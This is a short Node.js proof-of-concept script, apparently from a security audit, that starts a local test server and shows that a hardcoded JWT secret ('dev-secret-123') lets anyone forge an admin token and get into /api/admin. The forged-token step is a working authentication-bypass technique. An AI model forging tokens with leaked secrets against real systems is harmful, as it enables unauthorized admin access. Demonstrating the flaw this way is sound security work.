'use strict';

const jwt = require('jsonwebtoken');
const { startServer, call, logReq, logRes, hr } = require('./_helper');

(async () => {
  const { server, base } = await startServer();
  hr('PoC V2 - жорстко закодований секрет JWT, CWE-798 / CWE-321');

  logReq('GET', '/api/admin');
  logRes(await call(base, 'GET', '/api/admin'));

  const LEAKED_SECRET = 'dev-secret-123';
  const forged = jwt.sign({ sub: 'attacker', role: 'admin' }, LEAKED_SECRET, { expiresIn: '1h' });
  console.log(`Викуваний токен (підписаний відомим секретом "${LEAKED_SECRET}"):`);
  console.log(`  ${forged}`);
  console.log('');

  logReq('GET', '/api/admin', { token: forged });
  const res = await call(base, 'GET', '/api/admin', { token: forged });
  logRes(res);

  console.log(`РЕЗУЛЬТАТ: доступ до адмін-панелі ${res.status === 200 ? 'ОТРИМАНО (повний перелік користувачів)' : 'відхилено'}.`);
  server.close();
})();
